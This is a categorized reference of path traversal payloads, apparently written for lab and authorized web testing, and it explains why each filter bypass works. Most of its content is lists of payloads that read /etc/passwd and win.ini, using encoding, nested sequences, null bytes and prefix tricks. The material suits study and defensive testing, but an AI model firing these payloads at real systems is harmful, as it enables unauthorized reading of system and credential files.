# Path Traversal Payloads — Reference & Explanations

A categorized collection of path traversal (directory traversal) payloads used against file-handling endpoints during security testing (e.g. PortSwigger Web Security Academy labs, Burp Suite manual testing). Each category includes the payloads **and** an explanation of why it works.

> **Scope:** For authorized testing only — your own labs, CTFs, or applications you have explicit permission to test. Unauthorized use against systems you don't own or have permission to test is illegal in most jurisdictions.

## Background: why path traversal happens at all

Path traversal (a.k.a. directory traversal, dot-dot-slash) exploits the fact that most filesystems resolve `..` as "go up one directory" and will happily process this during path resolution. When an application builds a filesystem path by concatenating user input (like a filename parameter) onto a base directory, without properly resolving and validating the *final* path, the user can inject sequences that walk the path back out of the intended directory and into arbitrary parts of the filesystem.

```
Intended: /var/www/images/ + "photo.png"        → /var/www/images/photo.png
Abused:   /var/www/images/ + "../../etc/passwd" → /etc/passwd
```

---

## 1. Basic Traversal

```
# Basic path traversal payloads
# Standard starting points — try these first against any filename/path parameter.

../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd

# Windows equivalents
..\..\..\windows\win.ini
..\..\..\..\windows\win.ini
..\..\..\..\..\windows\win.ini
```

No defense at all, or a defense that only checks the filename's *extension*
or *existence*, not its resolved path. The app concatenates user input
straight into a filesystem call (`open()`, `fopen()`, etc.), and the OS
resolves `..` as "parent directory" during that call — exactly as it would
for a shell command. Multiple `../` just chains that resolution upward.

---

## 2. Absolute Paths

```
# Absolute path payloads
# Some applications accept absolute paths without requiring traversal sequences at all.

/etc/passwd
/etc/hosts
/etc/hostname
/etc/os-release
/windows/win.ini
C:\Windows\win.ini
C:/Windows/win.ini
```

If the app does something like `base_dir + user_input` without checking that
`user_input` doesn't already *start* with `/` (or a drive letter on
Windows), most filesystem/path-join functions will discard `base_dir`
entirely when given an absolute path — because that's correct POSIX path-join
behavior, just not what the developer expected.

---

## 3. Nested Traversal Sequences

```
# Nested traversal sequences
# Useful when an application strips "../" non-recursively (only once, not in a loop).
# Stripping "../" once from "....//" leaves a valid "../" behind.

....//....//....//etc/passwd
....\/....\/....\/etc/passwd
..././..././.../etc/passwd
....\\....\\....\\windows\win.ini
```

Exploits a filter that does a **single, non-recursive** string replace of
`../` → `` (empty string). Given `....//`, stripping the one `../` substring
found inside it (positions 2-4: `../`) leaves `../` behind — the filter ran
once, found one match, and didn't re-scan the result. Recursive/iterative
filters (loop until no more matches) defeat this; one-pass filters don't.

---

## 4. URL Encoding

```
# URL encoding payloads
# Applications sometimes decode URL-encoded characters before (or instead of)
# filtering for literal "../" strings, so an encoded sequence slips past a
# naive filter and is decoded into "../" downstream.

# Encoding reference:
#   Single encoding      -> %2e%2e%2f
#   Uppercase encoding    -> %2E%2E%2F
#   Encoded backslash     -> %2e%2e%5c
#   Double encoding       -> %252e%252e%252f
#   Encoded slash only    -> %2f
#   Encoded dot only      -> %2e

%2e%2e%2f%2e%2e%2fetc/passwd
%2E%2E%2F%2E%2E%2Fetc/passwd
%2e%2e%5c%2e%2e%5cwindows/win.ini
%252e%252e%252fetc/passwd
```

The validation/filter logic often runs on the **raw request string**, before
the framework performs URL-decoding. If the filter checks for the literal
substring `../` but the web server/framework decodes `%2e%2e%2f` → `../`
*after* that check (e.g. at the routing layer or filesystem API boundary),
the encoded form sails through the filter and becomes a real traversal
sequence downstream.

---

## 5. Non-Standard Encoding

```
# Non-standard encoding payloads
# Some servers/frameworks normalize unusual encoded separators (overlong UTF-8,
# fullwidth Unicode lookalikes) into their ASCII equivalents during decoding.
# These are compatibility tests, not guaranteed bypasses — modern URL parsers
# commonly reject invalid or non-standard encodings.

..%c0%af..%c0%afetc/passwd
..%ef%bc%8f..%ef%bc%8fetc/passwd
..%5c..%5cwindows\win.ini
%2e%2e%5c%2e%2e%5cwindows\win.ini
```

- `%c0%af` is an **overlong UTF-8 encoding** of `/` (U+002F )— technically
  invalid UTF-8 (the character has a valid single-byte encoding, so a
  2-byte encoding is non-canonical), but some older/lenient decoders
  (notably older IIS/Tomcat versions) decoded it anyway.
- `%ef%bc%8f` is the UTF-8 encoding of U+FF0F, the **fullwidth solidus**
  (a different Unicode code point that merely *looks like* `/`). Some
  normalization routines fold fullwidth forms to their ASCII equivalents,
  turning this into a real `/` after the security filter has already run.

These are increasingly unreliable against modern, strict parsers — include
them for completeness/legacy targets, not as a primary technique.

---

## 6. Path Prefix Validation Bypass

```
# Payloads for path prefix validation bypass
# Some applications only check that the supplied path *starts with* an
# allowed directory (e.g. "/var/www/images/"), then do no further checks.
# Appending traversal sequences after that prefix satisfies the check while
# still escaping the intended directory.
#
# This is the technique used in PortSwigger's "validation of start of path" lab.

/var/www/images/../../../etc/passwd
/var/www/images/../../../../etc/passwd
/var/www/images/../../../../../etc/passwd
```

Exploits a validator that checks `user_path.startswith(allowed_dir)` as its
*only* check, then passes the **unmodified** string to the filesystem. The
string literally starts with `/var/www/images/`, satisfying the check — but
filesystem path resolution doesn't care where a path *starts*, only where it
*resolves to* after processing every `..` in it. Check-the-string vs.
resolve-then-check-the-result is the whole bug.

---

## 7. Null Byte Extension Bypass (Legacy)

```
# File extension validation bypass (null byte) — LEGACY TECHNIQUE
# Some applications require a specific extension (e.g. ".png"). Older/vulnerable
# runtimes treated %00 (a null byte) as a string terminator in C-based file
# APIs, so the filename ended at the null byte, discarding everything after
# it — including the extension the validator checked for.
#
# Modern application runtimes generally reject null bytes in filesystem paths,
# so don't expect this to work on anything built in the last decade-plus.

../../../etc/passwd%00.png
../../../../etc/passwd%00.jpg
../../../../../etc/passwd%00.gif
```

Legacy C-string behavior: many lower-level filesystem APIs (historically,
PHP wrapping C's `fopen`) treat `\0` as a string terminator. The
*validation* layer (often a higher-level language string check, e.g. "does
this end in `.png`?") sees the full string including `%00.png` and passes.
The *filesystem* layer, written in C, stops reading at the null byte and
opens `/etc/passwd`. Patched in PHP 5.3.4+ and essentially dead against
modern runtimes — included for historical/legacy-system completeness.

---

## 8. Mixed Slash/Backslash Separators

```
# Mixed slash and backslash payloads
# Linux generally only treats "/" as a separator. Windows accepts both "/" and
# "\" in many path-handling contexts. A filter written with only one
# separator in mind (e.g. only stripping "../") can miss "..\" or mixed forms.
# Which combinations work depends entirely on the app's OS, normalization,
# and filter logic.

..\..\..\etc/passwd
../..\../etc/passwd
..\../..\etc/passwd
../../..\..\etc/passwd
....//....\\....//etc/passwd
....\\....//....\\etc/passwd
```

Exploits a filter that's aware of only one OS's path separator convention.
A filter written to strip `../` (forward slash) on an app that's actually
running on, or proxied through, something that also accepts `\` as a
separator (Windows, and many Windows-influenced path-parsing libraries) will
miss `..\`. Mixing both in one payload covers filters that handle one but
not the other, or that normalize separators inconsistently at different
layers.

---

## 9. Traversal Depth Brute-Force

```
# Traversal with different depths
# When you don't know how deep the application's working directory is
# relative to the filesystem root, brute-force a range of depths — extra
# "../" beyond the root is simply ignored by most filesystems, and too few
# just lands you in a directory that still exists, so it's safe to overshoot.

../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd

# Windows equivalents
..\windows\win.ini
..\..\windows\win.ini
..\..\..\windows\win.ini
..\..\..\..\windows\win.ini
..\..\..\..\..\windows\win.ini
```

Not a bypass technique — a **reconnaissance** technique. You don't know how
many directories deep the app's working directory sits relative to `/`.
Extra `../` beyond the filesystem root is a no-op on virtually every OS
(you can't go "above" `/`), so overshooting the depth is harmless; the ladder
finds the right depth without needing to know it in advance.

---

## 10. Encoded Separators (Mixed)

```
# Traversal with URL-encoded separators
# Combining encoded dots/slashes with raw ones can slip past filters that
# only check for one form or the other, while still decoding to a valid
# traversal sequence once the server's URL-decode step runs.

%2e%2e%2fetc/passwd
%2e%2e/%2e%2e/etc/passwd
../%2e%2e%2fetc/passwd
%2e%2e%5cwindows\win.ini
%2e%2e%5c%2e%2e%5cwindows\win.ini
```

Same principle as #4, but mixing encoded and raw forms in a single payload
to defeat filters that look for an **all-or-nothing** pattern — e.g. a
regex matching `(\.\.\/)+` won't match `%2e%2e/` even though, post-decode,
it's the identical byte sequence.

---

## 11. Double URL Encoding

```
# Double URL encoding
# If the app's input validation/sanitization runs BEFORE a second,
# implicit URL-decode (e.g. by a framework or proxy later in the pipeline),
# a filter that only decodes once won't see "../" at filter time — only
# after the second decode does the payload become a real traversal sequence.
#
# PortSwigger's "superfluous URL-decode" lab demonstrates this exact behaviour.

%252e%252e%252fetc/passwd
%252e%252e%252f%252e%252e%252fetc/passwd
..%252f..%252f..%252fetc/passwd
%252e%252e%255cwindows%255cwin.ini
```

`%25` is the URL-encoding of `%` itself, so `%252e` decodes once to `%2e`
and only decodes **again** to `.`. This targets apps where:
1. A **validator/WAF** does one decode pass, checks for `../`, sees `%2e%2e%2f`
   (not yet `../`), and passes it as safe.
2. The **web/application server** independently performs its own decode
   pass later in the pipeline (e.g. on the raw request before routing),
   decoding `%252e%252e%252f` → `%2e%2e%2f` → effectively meaning a second
   decode occurs somewhere and ultimately yields `../`.

This is exactly PortSwigger's "superfluous URL-decode" lab: the app decodes
the path twice, but only validates once, in between the two decodes.

---

## 12. Combined Restrictions

```
# Traversal with application-specific/combined restrictions
# When an application layers multiple defenses (expected directory prefix +
# expected extension, etc.), combine the matching bypass techniques. These
# only work when the app's validation and decoding ORDER permits them —
# e.g. decode-then-validate vs validate-then-decode changes which payload wins.

# Expected directory + encoded traversal
/var/www/images/%2e%2e/%2e%2e/%2e%2e/etc/passwd

# Expected directory + nested traversal
/var/www/images/....//....//....//etc/passwd

# Expected extension + encoded traversal (null byte, legacy only)
..%2f..%2f..%2fetc/passwd%00.png
```

Real targets often stack defenses (prefix check **and** extension check,
**and** some encoding normalization). Combining techniques — e.g. an
encoded traversal sequence *inside* the expected prefix, with a faked
expected extension via null byte — targets apps where each individual
defense is bypassable on its own, but only when chained correctly, because
the defenses run in a specific order (and that order is what determines
which combined payload succeeds).

---

## General testing methodology

1. **Identify the sink**: find parameters that look like filenames, paths,
   template names, or "include" parameters.
2. **Start basic**: try the depth ladder (#9) with `/etc/passwd` or
   `win.ini` as your canary file — something predictable you can confirm by
   content.
3. **Observe the failure mode**: a generic 500 error vs. a specific "invalid
   path" message vs. silent failure tells you whether there's a filter and
   roughly what kind.
4. **Escalate by category**: if basic traversal is blocked, try encoding
   (#4), then double-encoding (#11), then nested sequences (#3), then mixed
   separators (#8), matching the apparent defense to likely bypass.
5. **Use Burp's Intruder or a script** (see `test_harness.py`) to fire the
   whole payload set at once and diff response length/status/timing, rather
   than testing one at a time by hand.

---
